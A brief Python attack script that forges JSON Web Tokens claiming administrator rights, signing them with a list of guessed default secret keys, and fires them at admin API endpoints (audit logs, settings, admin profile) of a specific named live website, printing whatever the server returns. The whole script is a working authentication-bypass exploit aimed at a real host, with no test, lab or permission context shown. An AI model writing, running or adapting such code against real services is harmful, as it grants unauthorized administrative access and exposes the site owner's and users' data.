import hmac,hashlib,base64,json,time,requests,sys
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=")
def make(secret, claims):
    h=b64(json.dumps({"alg":"HS256","typ":"JWT"},separators=(',',':')).encode())
    p=b64(json.dumps(claims,separators=(',',':')).encode())
    sig=b64(hmac.new(secret.encode(), h+b"."+p, hashlib.sha256).digest())
    return (h+b"."+p+b"."+sig).decode()
now=int(time.time())
for secret in ["your-secret-key-change-in-production","secret","jwt-secret","cdk-recharge-system"]:
    t=make(secret,{"user_id":1,"is_admin":True,"username":"admin","exp":now+86400})
    for path in ["/api/v1/auth/admin/me","/api/v1/admin/audit-logs","/api/v1/admin/settings"]:
        try:
            r=requests.get("https://cdk.zhiliuai.org"+path,headers={"Authorization":"Bearer "+t},timeout=15)
            print(secret[:12],path,r.status_code,r.text[:200],flush=True)
        except Exception as e:
            print(secret[:12],path,"ERR",e,flush=True)
